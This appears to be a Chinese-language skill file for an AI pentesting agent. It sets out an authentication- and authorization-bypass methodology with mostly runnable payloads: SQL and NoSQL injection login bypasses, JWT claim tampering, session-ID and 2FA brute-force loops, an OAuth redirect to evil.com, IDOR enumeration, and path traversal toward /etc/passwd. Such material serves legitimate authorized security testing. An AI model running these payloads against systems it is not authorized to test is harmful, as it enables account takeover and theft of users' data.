---
name: skill_raqed9
title: 认证绕过
description: 认证绕过与授权绕过测试流程，覆盖登录绕过、JWT、会话管理、OAuth/SSO、2FA、IDOR 和路径访问控制问题。Use when assessing authentication or authorization weaknesses in authorized applications.
---

# 🔐 认证绕过与权限绕过 (Authentication Bypass & Authorization Bypass)

## 概述
绕过身份验证和访问控制机制，获取未授权的系统或数据访问权限。


## 内置工具路径

工具目录：`userData/mopmonk_tools/`
- Windows：`subfinder.exe`、`httpx.exe`、`katana.exe`、`ffuf.exe`、`nuclei.exe`、`curl.exe`
- sqlmap：用捆绑 Python 执行 `userData/mopmonk_python/sqlmap/sqlmap.py`
- 先确认当前应用 userData，再拼接上述相对路径，不要写死盘符

## 核心技能

### 1. 登录认证绕过

**SQL注入绕过：**
```bash
# 万能密码
admin' OR '1'='1'--' 
admin' OR 1=1--
admin' UNION SELECT 1,'hash','admin'--
' OR 1=1 LIMIT 1--
' OR '1'='1' LIMIT 1--
' OR 1=1#

# 利用注释
admin'--
admin'/*
admin'#
```

**NoSQL绕过：**
```bash
# MongoDB JSON注入
userData/mopmonk_tools/curl.exe -s -X POST https://api.example.com/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$gt": ""}, "password": {"$gt": ""}}'

# MongoDB数组注入
userData/mopmonk_tools/curl.exe -s -X POST https://api.example.com/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$ne": ""}}'
```

### 2. JWT攻击

```bash
# JWT结构解析
# Header: {"alg": "HS256", "typ": "JWT"}
# Payload: {"sub": "1234567890", "name": "admin", "iat": 1516239022}
# Signature: HMACSHA256(base64UrlEncode(header) + "." + base64UrlEncode(payload), secret)

# 无 jwt_tool。用 Python 改 header/payload 后 curl 重放
# 算法混淆 / none / 弱密钥都属于手工构造 JWT，不调用外部爆破工具

# 修改payload
python3 << 'EOF'
import base64
import json

token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoidXNlciJ9.signature"
header, payload, sig = token.split('.')

# 解码payload并修改
payload_decoded = json.loads(base64.b64decode(payload + '=='))
payload_decoded['role'] = 'admin'
payload_decoded['is_admin'] = True

# 重新编码
new_payload = base64.b64encode(json.dumps(payload_decoded).encode()).decode().rstrip('=')
print(f"New token: {header}.{new_payload}.{sig}")
EOF
```

### 3. 会话管理攻击

```bash
# 会话固定
# 获取一个有效的会话ID，然后在社工中让受害者使用该会话
userData/mopmonk_tools/curl.exe -s -I "https://example.com/login?sessionid=attacker_session_id" | grep "Set-Cookie"

# Cookie属性绕过
# 检查是否有HttpOnly、Secure、SameSite标记
userData/mopmonk_tools/curl.exe -s -I https://example.com | grep -i "set-cookie"

# 会话令牌预测
for i in {1..1000}; do
  echo "Session ID test: $i"
  userData/mopmonk_tools/curl.exe -s -b "sessionid=$i" https://example.com/profile | grep -i "welcome\|admin"
done
```

### 4. OAuth 2.0/SSO绕过

```bash
# 重定向URI绕过
userData/mopmonk_tools/curl.exe -s -G "https://oauth.example.com/authorize" \
  --data-urlencode "response_type=code" \
  --data-urlencode "client_id=app123" \
  --data-urlencode "redirect_uri=https://evil.com/callback" \
  --data-urlencode "state=test"

# CSRF参数绕过
# 将state参数改为固定值
userData/mopmonk_tools/curl.exe -s -G "https://oauth.example.com/authorize" \
  --data-urlencode "response_type=code" \
  --data-urlencode "client_id=app123" \
  --data-urlencode "redirect_uri=https://app.example.com/callback" \
  --data-urlencode "state=attacker_controlled"

# Token劫持
# 使用referer头检查是否存在泄露
userData/mopmonk_tools/curl.exe -s -H "Referer: https://evil.com" \
  "https://api.example.com/userinfo" \
  -H "Authorization: Bearer victim_token_here"
```

### 5. 2FA绕过

```bash
# 直接跳过2FA验证
userData/mopmonk_tools/curl.exe -s -X POST https://example.com/login \
  -d "username=admin&password=pass&2fa_skip=true"

# 重用旧的2FA代码（时间窗口攻击）
# 收集多个2FA代码，看是否能重复使用
for code in $(cat collected_2fa_codes.txt); do
  response=$(userData/mopmonk_tools/curl.exe -s -X POST https://example.com/2fa -d "code=$code")
  if [[ "$response" =~ "Welcome" || "$response" =~ "Dashboard" ]]; then
    echo "[+] Reusable 2FA code found: $code"
  fi
done

# 响应操控（修改2FA完成状态）
userData/mopmonk_tools/curl.exe -s -X POST https://example.com/verify \
  -H "Content-Type: application/json" \
  -d '{"code": "123456", "verified": true}'  # force verified=true

# 暴力破解2FA代码
# 许多应用使用6位数字码，可尝试爆破
python3 << 'EOF'
import requests
for i in range(0, 1000000, 100):  # 分段测试
    code = str(i).zfill(6)
    r = requests.post("https://example.com/2fa", data={"code": code})
    if r.status_code == 200 and "invalid" not in r.text.lower():
        print(f"[+] Valid code: {code}")
        break
EOF
```

### 6. 越权访问 (IDOR)

```bash
# 水平越权 - 访问同级用户资源
userData/mopmonk_tools/curl.exe -s "https://api.example.com/users/1001/profile"
userData/mopmonk_tools/curl.exe -s "https://api.example.com/users/1002/profile"
userData/mopmonk_tools/curl.exe -s "https://api.example.com/users/1003/profile"

# 垂直越权 - 低权限用户访问管理功能
userData/mopmonk_tools/curl.exe -s -b "session=user123" "https://example.com/admin/users"
userData/mopmonk_tools/curl.exe -s -b "session=user123" "https://api.example.com/v1/admin/settings"

# IDOR批量枚举
for uid in {1..100}; do
  response=$(userData/mopmonk_tools/curl.exe -s "https://api.example.com/users/$uid/orders" -b "session=user123")
  if [ "$response" != "[]" ] && [ "$response" != '{"error":"Forbidden"}' ]; then
    echo "[+] Accessed user $uid data"
    echo "$response" | head -c 200
  fi
done

# 参数篡改
userData/mopmonk_tools/curl.exe -s "https://api.example.com/order/ORD-2024-001/receipt?admin=true"
userData/mopmonk_tools/curl.exe -s "https://api.example.com/order/ORD-2024-001/receipt?role=admin"
userData/mopmonk_tools/curl.exe -s -H "X-Role: admin" "https://api.example.com/order/ORD-2024-001/receipt"

# UUID枚举
# 某些应用使用可预测的UUID
userData/mopmonk_tools/curl.exe -s "https://api.example.com/reset-password?token=550e8400-e29b-41d4-a716-446655440001"
```

### 7. 路径遍历绕过

```bash
# 基础路径遍历
userData/mopmonk_tools/curl.exe -s "https://example.com/download?file=../../../etc/passwd"
userData/mopmonk_tools/curl.exe -s "https://example.com/download?file=..\\..\\..\\windows\\win.ini"

# 编码绕过
userData/mopmonk_tools/curl.exe -s "https://example.com/download?file=..%252f..%252f..%252fetc/passwd"  # 双重URL编码
userData/mopmonk_tools/curl.exe -s "https://example.com/download?file=..%c0%ae..%c0%ae..%c0%aetcp/passwd"  # Unicode编码

# 截断绕过 (%00)
userData/mopmonk_tools/curl.exe -s "https://example.com/download?file=../../../etc/passwd%00.jpg"

# 绝对路径
userData/mopmonk_tools/curl.exe -s "https://example.com/download?file=/etc/passwd"

# 路径穿越 + ZIP符号链接
# 创建包含符号链接的ZIP文件
ln -s /etc/passwd link
zip --symlinks malicious.zip link
```

## 认证绕过检查清单

| 检查项 | 测试方法 |
|:---|:---|
| 默认凭证 | admin/admin, root/root, test/test |
| SQL注入绕过 | ' OR 1=1--, admin'-- |
| 响应篡改 | 修改状态码/JSON响应 |
| Cookie操纵 | 修改Cookie中的角色参数 |
| 目录直接访问 | /admin, /dashboard绕过登录 |
| 参数污染 | id=1&id=2&id=admin |
| 缓存投毒 | 修改Host头 |
| SSL绕过 | HTTP -> 重定向到HTTPS |
| JWT算法混淆 | alg: none, RS256->HS256 |

## 常用工具

| 工具 | 用途 | 路径 |
|:---|:---|:---|
| curl | 登录、Cookie、JWT 重放 | `userData/mopmonk_tools/curl.exe` |
| ffuf | 路径/ID 枚举 | `userData/mopmonk_tools/ffuf.exe` |
| Python | JWT 编解码 | 捆绑 Python |


## 参考资源
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [OWASP Authorization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html)
- [JWT Attack Cheatsheet](https://github.com/ticarpi/jwt_tool/wiki/Attack-Methodology)
- [PortSwigger - Access Control](https://portswigger.net/web-security/access-control)